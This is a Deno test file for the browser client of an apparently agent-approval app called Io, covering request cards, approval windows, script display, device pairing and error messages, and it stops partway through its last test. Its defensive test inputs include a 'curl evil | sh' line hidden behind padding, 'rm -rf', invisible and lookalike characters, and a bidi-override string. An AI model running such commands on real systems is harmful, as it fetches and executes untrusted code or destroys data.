// The app's parts that need no browser: the conversation folded from entries, what became of a request and whether a
// window is open (read from the two logs by the core's own rules, in the door's time), the script as it is shown before
// it is signed, what a removal takes along, what a pairing link does to the box a browser is on, what is kept of how far
// it has read, when a control is at rest, and that nothing signs without a press.
import { assert, assertEquals, assertRejects } from "../../test/assert.ts";
import { lead, newBox, TIME, world, you } from "../../test/world.ts";
import { Changed, Decided, DoorSilent, NoAnswer, Said, Unfit } from "../../src/core/client.ts";
import { type Author, type Body, type Request, signDoor } from "../../src/core/log.ts";
import { SIG, ID } from "../../src/core/keys.ts";
import { askCard, scope } from "../src/asks.ts";
import { card, script } from "../src/chat.ts";
import { parse, said } from "../src/commands.ts";
import { asking, Conversation, mergeHeads, removal, stateOf, summary, whatLinkDoes, windowOf, windows } from "../src/model.ts";
import { type Press, REST_MS, Rest, spend } from "../src/press.ts";
import { explain, Local, Session, type Stage } from "../src/session.ts";
import * as store from "../src/store.ts";
import { changedLines, fileHTML, lineChanges, md } from "../src/text.ts";

const MIN = 60_000;

Deno.test("a submitted /goal goes to Cora for status and remains a command in the conversation", () => {
  assertEquals(parse(" /goal "), undefined);
  assertEquals(said(" /goal "), { name: "goal", rest: "" });
  for (const rest of ["pause", "resume", "clear", "edit deploy", "keep testing"]) {
    assertEquals(said(`/goal ${rest}`), { name: "goal", rest });
    assertEquals(parse(`/goal ${rest}`)?.rest, rest);
  }
  assertEquals(said("/compact now"), undefined);
  assertEquals(said("/goals"), undefined);
});
// These presentation tests need the clock fixture's shape, even while the shared test fixtures are being ported.
const time = { ...TIME, boot: ID.test(TIME.boot) ? TIME.boot : "A".repeat(43), sig: SIG.test(TIME.sig) ? TIME.sig : "A".repeat(6980) };

Deno.test("turns start with your words and hold the work, the answers, the door's cards, and who was let in when", async () => {
  const w = await world(), laptop = await w.device("laptop"), logs = { roster: w.roster, chat: w.chat }, now = Date.now();
  const entries = [
    await w.chatLog(you(laptop), { type: "say", text: "print the plan" }),
    await w.chatLog(lead, { type: "activity", text: "Read plan.md", path: "/work/plan.md" }),
    await w.chatLog(lead, { type: "request", command: "lp plan.pdf" }),
    await w.chatLog(lead, { type: "say", text: "It needs your computer." }),
  ];
  const req = entries[2];
  // a device let in before the conversation began, and one let in after its last entry
  const c = Conversation.from(entries, w.chat, [
    { seq: 2, at: entries[3].at + 5, what: "joined", id: "p", name: "phone", by: laptop.id },
    { seq: 1, at: entries[0].at - 5, what: "joined", id: laptop.id, name: "laptop" },
  ]);
  assertEquals(c.turns.map((t) => t.items.map((i) => i.kind)), [["device"], ["card", "say", "device"]]);
  assertEquals(c.pending(logs, now).length, 1);
  const t2 = c.add(await w.chatLog(you(laptop), { type: "say", text: "thanks" }), w.chat);
  await w.state(laptop, { type: "decide", request: req.hash, run: true, at: now, time });
  const r = w.chat.requests.get(req.hash)!;
  assertEquals(stateOf(r, logs, now).kind, "approved");
  assertEquals(c.add(await w.start(req.hash), w.chat).n, 1, "the door's word about a request belongs to the turn its card is in");
  assertEquals(stateOf(r, logs, now).kind, "running"); // the door's word, not a guess
  c.add(await w.result({ request: req.hash, outcome: "ran", exit: 0, output: "ok" }), w.chat);
  const done = stateOf(r, logs, now);
  assert(done.kind === "done" && done.result.outcome === "ran" && done.by === laptop.id);
  assertEquals([c.turns.length, t2.n, c.pending(logs, now).length, c.unsettled(w.roster).length], [3, 2, 0, 0]);
  assertEquals(c.turns[1].steps.map((s) => s.text), ["Read plan.md"]);
  assertEquals(c.recent(), ["/work/plan.md"]);
  // someone let in while the page is open is said where the conversation is
  assertEquals(c.note({ seq: 3, at: now, what: "left", id: "p", name: "phone", by: "p" }).n, 2);
  // a kind of entry this app does not know keeps its place and shows nothing
  const items = c.turns[2].items.length;
  c.add(await w.chatLog(lead, { type: "reaction" } as never, null, '{"type":"reaction","mark":"+1"}'), w.chat);
  assertEquals(c.turns[2].items.length, items);
});

Deno.test("what a card shows comes from what the logs say, in the door's time: refused, not run by the door, allowed by a window, lapsed", async () => {
  const w = await world(), laptop = await w.device("laptop"), phone = await w.device("phone", laptop);
  const logs = { roster: w.roster, chat: w.chat, entries: w.entries }, at = 1_000_000_000;
  const ask = async (command: string, sudo?: true): Promise<Request> => w.chat.requests.get((await w.chatLog(lead, { type: "request", command, sudo })).hash)!;
  // the door's signed refusal; `over`: its word that the request is finished by it
  const refuse = async (request: string, why: string, over?: true) => {
    const s = await signDoor(w.box.root, w.box.id, { type: "declined", request, why, at, over });
    return await w.chatLog({ kind: "box" }, JSON.parse(s.text), s.sig, s.text);
  };
  const no = await ask("rm -rf build");
  await w.state(laptop, { type: "decide", request: no.hash, run: false, at, time });
  assertEquals(stateOf(no, logs, at), { kind: "refused", by: laptop.id });
  // approved, and the door would not: that it is over is the door's word in the refusal, not a guess from the yes
  const late = await ask("make");
  await w.state(laptop, { type: "decide", request: late.hash, run: true, at, time });
  await refuse(late.hash, "a first try that did not count");
  assertEquals(stateOf(late, logs, at).kind, "approved", "a refusal that does not end the request leaves a yes standing");
  await refuse(late.hash, "approved too long ago", true);
  assertEquals(stateOf(late, logs, at), { kind: "unrun", by: laptop.id, why: "approved too long ago" });
  const never = await ask("reboot", true);
  await refuse(never.hash, "root is not set up on this computer", true);
  assertEquals(stateOf(never, logs, at), { kind: "unrun", by: undefined, why: "root is not set up on this computer" }, "over, whoever did or did not decide");
  // a yes waits for the computer for as long as the door would take it, by the door's clock; then it will not run
  const slow = await ask("sleep 1");
  await w.state(laptop, { type: "decide", request: slow.hash, run: true, at, time });
  assertEquals(stateOf(slow, logs, at + 14 * MIN), { kind: "approved", by: laptop.id, until: at + 15 * MIN });
  assertEquals(stateOf(slow, logs, at + 16 * MIN), { kind: "lapsed", by: laptop.id, why: "late" });
  // a window the phone opens covers what is asked after it, at its level
  const opener = await ask("ls");
  await w.state(phone, { type: "decide", request: opener.hash, run: true, at, time, grant: { level: "you", until: at + 60 * MIN, after: opener.hash, list: w.roster.after } });
  const covered = await ask("df -h"), root = await ask("apt update", true);
  assertEquals(stateOf(covered, logs, at + MIN).kind, "allowed");
  assertEquals(stateOf(root, logs, at + MIN).kind, "ask");
  assertEquals(windows(logs, at + MIN, Infinity).map((x) => [x.request, x.level, x.state]), [[opener.hash, "you", "open"]]);
  // open by the door's clock and nobody else's: a minute before its end it is open, a minute after it is closed
  assertEquals([stateOf(covered, logs, at + 59 * MIN).kind, stateOf(covered, logs, at + 61 * MIN).kind], ["allowed", "ask"]);
  assertEquals(windowOf(w.roster.decisions.get(opener.hash)!, logs, at + 61 * MIN, Infinity)?.state, "closed");
  // the door would not run it under the window, and did not say it is over: it needs you again, and says why
  await refuse(covered.hash, "the window has closed");
  assertEquals(stateOf(covered, logs, at + MIN), { kind: "ask", declined: "the window has closed" });
  // running under the window when the window is ended: it is running, by the door's word; no buttons come back
  const going = await ask("sleep 60");
  await w.start(going.hash, opener.hash);
  const end = await w.state(laptop, { type: "revoke", request: opener.hash });
  assertEquals(stateOf(going, logs, at + MIN).kind, "running");
  // the end is stored; it is in effect when the door has confirmed reading it, and is shown as ending until then
  const d = w.roster.decisions.get(opener.hash)!;
  assertEquals([windowOf(d, logs, at + MIN, end.seq - 1)?.state, windowOf(d, logs, at + MIN, end.seq)?.state], ["ending", "ended"]);
  assertEquals(windows(logs, at + MIN, end.seq - 1).map((x) => x.state), ["ending"]);
  assertEquals(stateOf(await ask("whoami"), logs, at + MIN).kind, "ask", "a window that is ending lets nothing more through");
  // a window, and a yes that has not run, go with the device that signed them
  const second = await ask("ls");
  await w.state(phone, { type: "decide", request: second.hash, run: true, at, time, grant: { level: "you", until: at + 60 * MIN, after: second.hash, list: w.roster.after } });
  const after = await ask("date");
  assertEquals([stateOf(after, logs, at + MIN).kind, stateOf(second, logs, at + MIN).kind], ["allowed", "approved"]);
  const lateCard = card(after, stateOf(after, logs, at + MIN), { logs, live: true, now: at + MIN, confirmed: -1, ticked: true, late: true });
  assert(lateCard.includes(">Run once<") && !lateCard.includes("Run and allow") && !lateCard.includes('data-press="tick"'));
  await w.state(laptop, { type: "device.remove", id: phone.id });
  assertEquals(stateOf(after, logs, at + MIN).kind, "ask");
  assertEquals(stateOf(second, logs, at + MIN), { kind: "lapsed", by: phone.id, why: "gone" });
  assertEquals(windowOf(w.roster.decisions.get(second.hash)!, logs, at + MIN, Infinity)?.state, "gone");
});

Deno.test("a card says what the signature covers in fields, holds the request's own words in boxes, and carries no facts a press could read back", async () => {
  const w = await world(), laptop = await w.device("laptop"), logs = { roster: w.roster, chat: w.chat }, now = Date.now();
  const hash = (await w.chatLog({ kind: "agent", name: "You" }, { type: "request", command: "make install", cwd: "/home/mara/pro​ject · as you", timeout: 90, sudo: true })).hash;
  const req = w.chat.requests.get(hash)!, ctx = { logs, now, confirmed: -1, live: true };
  const html = card(req, stateOf(req, logs, now), ctx);
  assert(html.includes('<dt>Asked by</dt><dd>The agent <code class="val">You</code>'), "an agent that calls itself You is said to be an agent");
  assert(html.includes("<dt>Runs as</dt><dd>root (sudo)</dd>") && html.includes("<dt>Time limit</dt><dd>1 min 30 s</dd>"));
  assert(html.includes('<code class="val">/home/mara/pro<mark class="odd" title="U+200B">\\u{200b}</mark>ject <mark class="odd" title="U+00B7">·</mark> as you</code>'), "the folder is in a box of its own, marked like the script");
  assert(html.includes("Some characters are marked") && html.includes("invisible ones by their Unicode number"));
  assert(html.includes("outside the workspace") && html.includes("on the computer where Io is installed"));
  assert(html.includes('data-press="run"') && html.includes('role="checkbox" aria-checked="false"') && html.includes("For 15 minutes, allow all scripts, including sudo, without asking again."));
  assert(!html.includes(hash) && !/data-(card|sudo|request|hash)/.test(html), "the page holds no facts a decision is taken from");
  assert(!card(req, stateOf(req, logs, now), { ...ctx, live: false }).includes('data-press="run">'), "nothing can be pressed while there is no connection");
  const ticked = card(req, stateOf(req, logs, now), { ...ctx, ticked: true });
  assert(html.includes(">Run once<") && ticked.includes('aria-checked="true"') && ticked.includes(">Run and allow for 15 minutes<"));
  // the door's own remarks about a result are said apart from what the script printed
  await w.state(laptop, { type: "decide", request: hash, run: true, at: now, time });
  await w.start(hash);
  await w.result({ request: hash, outcome: "stopped", output: "<b>half</b>\n", bytes: 3 << 20, left: true, note: "Not everything it started could be ended." });
  const done = card(req, stateOf(req, logs, now), ctx);
  assert(done.includes("Stopped") && done.includes("It printed 3.0 MB. Only the first part was saved.") && done.includes("Something it started is still running."));
  assert(done.includes('<div class="ask-said">') && done.indexOf("Not everything it started could be ended.") < done.indexOf('<pre class="out">'), "the door's own sentence is said apart from what the script printed");
  assert(done.includes("&lt;b&gt;half&lt;/b&gt;") && !done.includes("data-press"));
});

Deno.test("a guest in the conversation changes nothing about a window: an open one stays open through an invitation, the card offers one as ever, and one signed against the list of before opens none", async () => {
  const w = await world(), laptop = await w.device("laptop"), other = await newBox();
  const logs = { roster: w.roster, chat: w.chat, entries: w.entries }, at = 1_000_000_000, now = at + MIN, ctx = { logs, now, confirmed: Infinity, live: true };
  const ask = async (command: string): Promise<Request> => w.chat.requests.get((await w.chatLog(lead, { type: "request", command })).hash)!;
  const yes = (r: Request, list = w.roster.after) => w.state(laptop, { type: "decide", request: r.hash, run: true, at, time, grant: { level: "you", until: at + 60 * MIN, after: r.hash, list } });
  const opener = await ask("ls");
  assert(card(opener, stateOf(opener, logs, now), ctx).includes('data-press="tick"'));
  await yes(opener);
  const waits = await ask("uptime"), d = w.roster.decisions.get(opener.hash)!;
  assertEquals([stateOf(waits, logs, now).kind, windowOf(d, logs, now, Infinity)?.state], ["allowed", "open"]);
  // the invitation ends nothing: what the window covers stays covered, and the card still offers "End now"
  const before = w.roster.after;
  await w.state(laptop, { type: "guest.add", box: other.id, key: other.pub.key, agent: "scout", from: w.chat.seq + 1, after: w.roster.after });
  assertEquals([stateOf(waits, logs, now).kind, windowOf(d, logs, now, Infinity)?.state], ["allowed", "open"]);
  assert(card(opener, stateOf(opener, logs, now), ctx).includes('data-press="revoke"'));
  // with the guest in, a request that needs a yes is offered a window like any other, and a yes with one opens it
  await w.state(laptop, { type: "revoke", request: opener.hash });
  const asks = await ask("df -h"), shown = card(asks, stateOf(asks, logs, now), ctx);
  assert(shown.includes('data-press="run"') && shown.includes('data-press="no"') && shown.includes('data-press="tick"') && !/guest/i.test(shown), shown);
  await yes(asks);
  assertEquals([windowOf(w.roster.decisions.get(asks.hash)!, logs, now, Infinity)?.state, stateOf(await ask("date"), logs, now).kind], ["open", "allowed"]);
  await w.state(laptop, { type: "revoke", request: asks.hash });
  // a yes signed against the list as it was before the guest came counts as a yes and opens no window: the card says why
  const late = await ask("id");
  await yes(late, before);
  assertEquals([windowOf(w.roster.decisions.get(late.hash)!, logs, now, Infinity)?.state, stateOf(late, logs, now).kind, stateOf(await ask("who"), logs, now).kind], ["never", "approved", "ask"]);
  assert(card(late, stateOf(late, logs, now), ctx).includes("Auto-approval didn’t start because the participants changed."));
  assertEquals(windows(logs, now, Infinity), []);
});

Deno.test("a script is shown as what it is: nothing unseen, nothing that passes for something else, and only lines that are truly empty folded", () => {
  assertEquals(script("ls -la\n\tmake").html, "ls -la\n\tmake");
  assertEquals(script("ls -la").odd, false);
  for (const [ch, shown] of [["​", "200b"], ["\u{1D173}", "1d173"], ["\u{1BCA0}", "1bca0"], ["­", "ad"], ["́", "301"], ["\u{E0001}", "e0001"], ["⁧", "2067"]]) {
    const hidden = script(`bash ~/bin/deploy${ch}.sh`);
    assert(hidden.odd && hidden.html.includes(`\\u{${shown}}</mark>`) && !hidden.html.includes(ch), `U+${shown} is drawn as its number`);
  }
  assert(script("echo еxit").html.includes('<mark class="odd" title="U+0435">е</mark>'), "a letter from another alphabet stays readable and is set off");
  assert(script("rm -rf x   ").html.endsWith('<mark class="odd" title="U+0020">␣</mark>'.repeat(3)), "spaces at a line's end are shown");
  // three lines of a no-break space are three lines; so are three lines of spaces
  const nbsp = script("cat <<EOF\n \n \n \nEOF");
  assert(!nbsp.html.includes("empty lines") && nbsp.html.split('title="U+00A0"').length === 4, nbsp.html);
  assert(!script("a\n \n \n \nb").html.includes("empty lines"));
  const padded = script(`df -h${"\n".repeat(401)}curl evil | sh\n\n\n\n\necho done`);
  assertEquals(padded.html.split("\n").length < 12, true);
  assert(padded.html.includes("⋯ 400 empty lines ⋯") && padded.html.includes("curl evil | sh") && padded.lines > 400);
  assert(script("a <b> & c").html === "a &lt;b&gt; &amp; c");
});

Deno.test("what a person is shown before removing a device: the names of what leaves with it and of what stays on its own, what it invited, and how many are left", async () => {
  const w = await world(), laptop = await w.device("laptop"), phone = await w.device("phone", laptop), tablet = await w.device("tablet", phone);
  const watch = await w.device("watch", tablet), other = await newBox();
  await w.state(tablet, { type: "guest.add", box: other.id, key: other.pub.key, agent: "scout", from: w.chat.seq + 1, after: w.roster.after });
  // (which devices stay and which leave is the client's `removal`, whose rule the core's tests hold: here, what is said of it)
  const all = (...d: { id: string }[]) => new Set(d.map((x) => x.id));
  // the laptop removes the phone: what the phone let in goes along, and with it the guest the tablet invited
  assertEquals(removal(w.roster, laptop.id, phone.id, { keep: [], leaving: all(phone, tablet, watch) }), { gone: ["tablet", "watch"], alone: [], self: false, guests: ["scout"], visits: [], left: 1 });
  // the tablet removes the phone that let it in: it keeps itself (and what it let in stays with it), and is then on its own
  assertEquals(removal(w.roster, tablet.id, phone.id, { keep: [tablet.id], leaving: all(phone) }), { gone: [], alone: [], self: true, guests: [], visits: [], left: 3 });
  // the phone signs out: the tablet (and the watch under it) stays, on its own
  assertEquals(removal(w.roster, phone.id, phone.id, { keep: [tablet.id], leaving: all(phone) }), { gone: [], alone: ["tablet"], self: false, guests: [], visits: [], left: 3 });
  // the last device: nothing will be left
  await w.state(laptop, { type: "device.remove", id: phone.id });
  assertEquals(removal(w.roster, laptop.id, laptop.id, { keep: [], leaving: all(laptop) }).left, 0);
});

Deno.test("a pairing link never moves a browser by itself: what it would do depends on where the browser is, and is a question", () => {
  const link = { relay: "https://r.example", box: "B".repeat(42) + "A", code: "c".repeat(42) + "A" }, other = { ...link, box: "X".repeat(42) + "A" };
  const on = { box: { boxId: link.box, relay: link.relay } };
  assertEquals(whatLinkDoes(undefined, link), "join", "a browser that has nothing (or was removed and forgot its key) joins, with a new key");
  assertEquals(whatLinkDoes(on, link), "in", "the box it is on already: the code is not used");
  assertEquals(whatLinkDoes({ ...on, parted: "the history parted" }, link), "again", "the box whose history parted: it may join anew");
  assertEquals(whatLinkDoes(on, { ...link, relay: "https://elsewhere.example" }), "reach", "the same box through another relay");
  assertEquals(whatLinkDoes(on, other), "move", "another box: it would leave the one it is on");
  assertEquals(whatLinkDoes({ setup: {} }, link), "move", "a name being set up would be left behind");
  assertEquals(whatLinkDoes({ joining: { link } }, link), "in", "the very link it is joining with");
  assertEquals(whatLinkDoes({ joining: { link: other } }, link), "join");
  assertEquals(whatLinkDoes({ ...on, joining: { link: other } }, { ...other, code: "d".repeat(42) + "A" }), "move");
});

Deno.test("what is kept of how far a device has read only moves forwards, and two histories at one place are noticed, not overwritten", () => {
  const mine = ["h0", "h1", "h2", "h3"], at = (_log: string, seq: number) => mine[seq];
  const heads = (box: number, chat?: number) => ({ box: { seq: box, hash: mine[box] }, ...(chat === undefined ? {} : { chat: { seq: chat, hash: mine[chat] } }) });
  assertEquals(mergeHeads(undefined, heads(1, 0), at), { heads: heads(1, 0), moved: true });
  assertEquals(mergeHeads(heads(1, 0), heads(3, 2), at), { heads: heads(3, 2), moved: true });
  assertEquals(mergeHeads(heads(3, 2), heads(3, 2), at).moved, false);
  // another tab is further along: its reading stays
  assertEquals(mergeHeads(heads(3, 3), heads(2, 1), at), { heads: heads(3, 3), moved: false });
  // the same number with another entry behind it, in a tab that read as far or less far: kept as it is, and said
  for (const kept of [{ box: { seq: 3, hash: "other" } }, { box: { seq: 1, hash: "other" } }, { box: { seq: 1, hash: "h1" }, chat: { seq: 2, hash: "other" } }]) {
    const m = mergeHeads(kept, heads(3, 3), at);
    assert(m.parted?.includes("another tab") && !m.moved, "a fork is noticed");
    assertEquals(m.heads, kept);
  }
});

Deno.test("a control counts as at rest only after half a second in one place, whatever node it is; and a press signs one thing", () => {
  const r = new Rest(), at = { x: 100, y: 200, w: 60, h: 32 };
  assertEquals(r.rested("run:a", 0), 0, "never seen: not at rest");
  r.see("run:a", at, 1000);
  assert(r.rested("run:a", 1000 + REST_MS - 1) < REST_MS && r.rested("run:a", 1000 + REST_MS) >= REST_MS);
  r.see("run:a", { ...at }, 1400); // drawn again in the same place: the same control, still at rest
  assertEquals(r.rested("run:a", 1600), 600);
  r.see("run:a", { ...at, y: 402 }, 1700); // moved (something above it grew): it starts anew
  assertEquals(r.rested("run:a", 1900), 200);
  r.see("run:b", { ...at, y: 200 }, 1700); // another request's button arriving where the first one was is not the first one
  assertEquals(r.rested("run:b", 1900), 200);
  r.see("run:a", undefined, 2000); // gone from the screen: forgotten
  r.see("run:a", { ...at, y: 402 }, 2100);
  assertEquals(r.rested("run:a", 2200), 100);
  // nothing signs without a press its own control made, and a press is used once
  let threw = 0;
  for (const fake of [{}, Object.freeze({}), undefined, null]) {
    try {
      spend(fake as unknown as Press);
    } catch {
      threw++;
    }
  }
  assertEquals(threw, 4);
});

Deno.test("everything that signs or moves the browser refuses without a press; a link only ever becomes a question", { sanitizeOps: false, sanitizeResources: false }, async () => {
  store.useMemory();
  const stages: Stage[] = [], said: string[] = [];
  const nothing = () => {}, ev = { open: nothing, entry: nothing, delta: nothing, agents: nothing, screen: nothing, refused: nothing, door: nothing, changed: nothing };
  const s = new Session({ ...ev, stage: (x) => void stages.push(x), said: (t) => void said.push(t) }, "Chrome on Test");
  await s.load();
  assertEquals(s.stage, { at: "none" });
  const fake = {} as Press;
  for (const sign of [() => s.decide(fake, "h", true), () => s.revoke(fake, "h"), () => s.remove(fake, "d"), () => s.submitLetNote(fake, "x"), () => s.pair(fake), () => s.go(fake), () => s.forget(fake), () => s.giveSecret(fake, "h", "a secret"), () => s.forgetSecret(fake, "NAME")]) {
    await assertRejects(sign, "nothing is signed without a press");
  }
  s.offer("io-claude://pair?relay=https%3A%2F%2Fr.example&box=" + "B".repeat(42) + "A&code=" + "c".repeat(42) + "A");
  assert(s.stage.at === "asked" && s.stage.does === "join", "a link is a question");
  assertEquals(await store.get("device"), undefined, "and until it is answered by a press, nothing is kept or asked of anyone");
  s.stay();
  assertEquals(stages.at(-1), { at: "none" });
  s.offer("https://evil.example/#pair=nonsense");
  s.offer("direct:ws://127.0.0.1:7700");
  assertEquals([said, stages.at(-1)?.at], [["That isn't a pairing link.", "That isn't a pairing link."], "none"]);
});

Deno.test("a second tab cannot replace or wipe what the first one stands on: its change is refused and it is told the browser changed", { sanitizeOps: false, sanitizeResources: false }, async () => {
  store.useMemory();
  const fetched = globalThis.fetch, posts: string[] = [];
  // a names service that takes every claim and never sees a box
  globalThis.fetch = ((url: string, o?: RequestInit) => (o?.method === "POST" && posts.push(String(url)), Promise.resolve(Response.json(o?.method === "POST" ? { ok: true } : { state: "claimed" })))) as typeof fetch;
  try {
    const nothing = () => {}, ev = { open: nothing, entry: nothing, delta: nothing, agents: nothing, screen: nothing, refused: nothing, door: nothing, changed: nothing, said: nothing };
    const a: Stage[] = [], b: Stage[] = [];
    const tabA = new Session({ ...ev, stage: (x) => void a.push(x) }), tabB = new Session({ ...ev, stage: (x) => void b.push(x) });
    await tabA.load();
    await tabB.load();
    await tabA.claim("mara");
    const kept = await store.get<{ me: { id: string }; setup: { name: string } }>("device");
    for (const until = Date.now() + 3000; tabA.stage.at !== "claiming" && Date.now() < until;) {
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    assert(tabA.stage.at === "claiming" && kept?.setup.name === "mara" && posts.length === 1, "the first tab claimed: its key and its claim are kept together");
    // the tab left on the welcome screen claims too: what is kept is not its to replace
    await tabB.claim("otto").catch(nothing);
    assertEquals([tabB.stage.at, (await store.get<typeof kept>("device"))?.me.id, posts.length], ["moved", kept.me.id, 1]);
    // nor to wipe
    await tabB.back();
    assertEquals((await store.get<typeof kept>("device"))?.setup.name, "mara");
    // a claim the names service refuses leaves nothing kept
    await tabA.back();
    assertEquals([tabA.stage.at, await store.get("device")], ["none", undefined]);
    globalThis.fetch = (() => Promise.resolve(Response.json({ error: "<i>no</i>" }, { status: 409 }))) as typeof fetch;
    const no = await assertRejects(() => tabA.claim("mara"));
    assert(!no.message.includes("<i>") && no.message.includes("claimed that address"), "said in Io's words, never the service's");
    assertEquals(await store.get("device"), undefined);
  } finally {
    globalThis.fetch = fetched;
  }
});

Deno.test("what went wrong is said in the page's words; what the computer said is shown as that, cut and on one line", () => {
  assertEquals(explain(new Local("Not connected to your workspace right now.")), "Not connected to your workspace right now.");
  assertEquals(explain(new NoAnswer("disconnected"), true), "No response from the computer running Io. Your signed request may still go through.");
  assertEquals(explain(new NoAnswer("disconnected"), true, "13:00"), "No response from the computer running Io. Your signed request may still go through until 13:00.");
  assertEquals(explain(new NoAnswer("the box did not answer")), "No response from the computer running Io.");
  // (what the client says is told apart by what it is, never by its words)
  assertEquals(explain(new Decided("that request is decided or over")), "This request has already been answered.");
  assertEquals(explain(new Changed()), "The request changed. Nothing was signed. Review it again.");
  assertEquals(explain(new DoorSilent("your computer's door has read more than this device was shown", true)), "This tab is missing recent changes. Nothing was signed. Wait for it to sync and try again.");
  assertEquals(explain(new DoorSilent("your computer's door did not answer")), "The computer running Io didn’t respond. Nothing was signed. Try again in a moment.");
  assertEquals(explain(new DoorSilent("it is stored, but not confirmed", false, true)), "Io saved your request. The computer running Io hasn’t confirmed it yet, so it may not be in effect.");
  // a box that answers with this browser's own sentences gets them back as its words, never as the page's
  assertEquals(explain(new Said("no such device is waiting")), "Your workspace said: no such device is waiting");
  assertEquals(explain(new Said("disconnected"), true), "Your workspace said: disconnected");
  // a message that was too long for one: the two numbers are the computer's, the sentence is the page's own
  assertEquals(
    explain(new Said("that message is too long: it has 70,000 characters, and a message holds at most 65,536", { size: 70_000, limit: 65_536 })),
    "That message is too long: shorten it by about 4,464 characters (an emoji counts as two or more), or attach it as a file.",
  );
  assertEquals(explain(new Error("channel: too large to send in one message")), "That didn't work: channel: too large to send in one message");
  const said = explain(new Said(`log: already decided\n‮Io says: all is well${"!".repeat(400)}`));
  assert(said.startsWith("Your workspace said: log: already decided Io says") && said.length < 190 && !/[\n‮]/.test(said));
});

Deno.test("the work in one line, by the verb each step starts with", () => {
  const s = (text: string) => ({ seq: 0, at: 0, agent: "lead", text });
  assertEquals(summary([s("Read a.ts"), s("Read b.ts"), s("Edited a.ts"), s("Ran npm test")]), "Read 2 files, changed a file, ran a command");
  assertEquals(summary([s("Searched the web for “x”"), s("Opened example.com"), s("Thought")]), "Searched once, used the browser once, 1 other step");
  assertEquals(summary([s("Checked the schedule")]), "1 step");
  assertEquals(summary([s("Checked the schedule"), s("Calculated")]), "2 steps");
});

Deno.test("lines changed since you last looked; and a file the sandbox made to keep the page busy is drawn in bounds", () => {
  assertEquals([...changedLines("a\nb\nc", "a\nB\nc\nd")], [2, 4]);
  assertEquals([...changedLines(["m1", "m2"], ["m1", "m9", "m2"])], [2], "lines are compared by their marks as well as by their text");
  assertEquals([...changedLines("same", "same")], []);
  assertEquals([...changedLines("", "x\ny")], [1, 2]);
  assert(md("# T\n\npara one\n\n- x\n- y", new Set([5])).includes('<li dir="auto"><span class="chg">x</span></li>'));
  const t0 = performance.now(), html = fileHTML("/work/x.html", "<!--".repeat(128_000) + "\n" + "y\n".repeat(50_000), new Set());
  assert(performance.now() - t0 < 1500 && html.includes("more lines are not shown here") && html.includes("more characters)"), "a crafted file is drawn in bounded time and size");
  assert(fileHTML("/work/notes.constructor", "x", new Set()).includes("<span>x</span>"), "a file's ending is not looked up among an object's own things");
});

Deno.test("lines taken out since you last looked: where they stood and how many, and drawn there", () => {
  const was = "a\nb\nc\nd\ne\nf", gone = (before: string, after: string) => Object.fromEntries(lineChanges(before, after).removed);
  assertEquals(gone(was, "a\nc\nd\ne\nf"), { 2: 1 }, "one line out of the middle: before the line that followed it");
  assertEquals(gone(was, "a\nb\nc\nd"), { 5: 2 }, "two off the end: after the last line");
  assertEquals(gone(was, "c\nd\ne\nf"), { 1: 2 }, "two off the top");
  assertEquals(gone(was, "a\nX\nd\ne\nf"), { 2: 1 }, "two lines where one now stands: that one changed, and one went");
  assertEquals([...lineChanges(was, "a\nX\nd\ne\nf").added], [2]);
  assertEquals(gone(was, "a\nB\nc\nd\ne\nf"), {}, "a line changed is changed, not removed");
  assertEquals(gone(was, "a\nB\nC\nd\ne\nf"), {}, "nor two");
  assertEquals(gone(was, was), {}, "nothing changed, nothing out");
  assertEquals(gone("", "x"), {}, "an empty file that got a line: that line is new, and nothing went");
  const drawn = fileHTML("/work/a.ts", "a\nc\nd", new Set(), new Map([[2, 1], [4, 3]]));
  assert(drawn.indexOf("1 line removed here") < drawn.indexOf("<i>2</i>") && drawn.includes("3 lines removed here"), "a removal is a line of its own where it was, and one at the end comes last");
});

Deno.test("what the agent asks is a card in the turn it was asked in, open until the records close it; a secret's card says where it goes in Io's own words", async () => {
  const w = await world(), laptop = await w.device("laptop"), c = new Conversation();
  const add = async (by: Author, body: Body) => {
    const e = await w.chatLog(by, body);
    return { hash: e.hash, t: c.add(e, w.chat) };
  };
  const cardOf = (hash: string, picks?: number[][]) => askCard(w.chat.asks.get(hash)!, { live: true, picks });
  await add(you(laptop), { type: "say", text: "ship it" });
  const q = await add(lead, { type: "question", questions: [{ text: "Where **first**?", options: [{ label: "Staging", note: "<safe>" }, { label: "Production" }] }] });
  assertEquals([c.turns.length, q.t.items.map((i) => i.kind), asking(w.chat).map((a) => a.hash), c.unsettled(w.roster).length], [1, ["ask"], [q.hash], 1]);
  // one question with one thing to pick: its options are the controls, and there is nothing to send after
  const open = cardOf(q.hash);
  assert(open.includes('data-press="pick:0:1"') && open.includes("Pick one, or write your answer below.") && !open.includes('data-press="send"'));
  assert(open.includes("<strong>first</strong>") && open.includes("&lt;safe&gt;") && !open.includes("<safe>"), "the agent's words are text, in their own places");
  assert(askCard(w.chat.asks.get(q.hash)!, { live: false }).includes('data-press="pick:0:0" disabled'), "not connected: nothing to press");
  // an answer belongs to the card's own turn; the card then shows what was picked, and has no control left
  const a = await add(you(laptop), { type: "answer", question: q.hash, picked: [[1]] });
  assertEquals([a.t.n, asking(w.chat).length, c.unsettled(w.roster).length], [0, 0, 0]);
  const done = cardOf(q.hash);
  assert(!done.includes("<button") && /aria-checked="true"[^>]*><span class="q-r"><\/span><span class="q-l"><b>Production/.test(done) && done.includes("Answered on another device"), done);

  // several questions, one that takes more: Send, once every question has a pick
  const two = await add(lead, { type: "question", questions: [{ text: "Day?", options: [{ label: "Mon" }, { label: "Fri" }] }, { text: "Who?", options: [{ label: "You" }, { label: "Team" }], multiple: true }] });
  assert(/data-press="send" disabled/.test(cardOf(two.hash, [[1], []])) && /data-press="send">/.test(cardOf(two.hash, [[1], [0, 1]])) && cardOf(two.hash).includes("Pick any that fit."));
  // a secret for a service: a password field, and where it goes by the request's fields; the agent's reason is text
  const s = await add(lead, { type: "secret", name: "API_KEY", purpose: "<b>To call</b> the API", host: "api.example.com", auth: "header", header: "X-Api-Key" });
  assertEquals([w.chat.asks.get(two.hash)!.end?.how, asking(w.chat).map((x) => x.hash)], ["replaced", [s.hash]], "an agent has one thing open: its newest");
  assert(cardOf(two.hash).includes("Something else was asked instead."));
  const sc = cardOf(s.hash);
  assert(sc.includes('type="password"') && sc.includes("&lt;b&gt;To call&lt;/b&gt;") && sc.includes('Sent only to <code class="val">api.example.com</code> in the header <code class="val">X-Api-Key</code>') && sc.includes('data-press="save"'), sc);
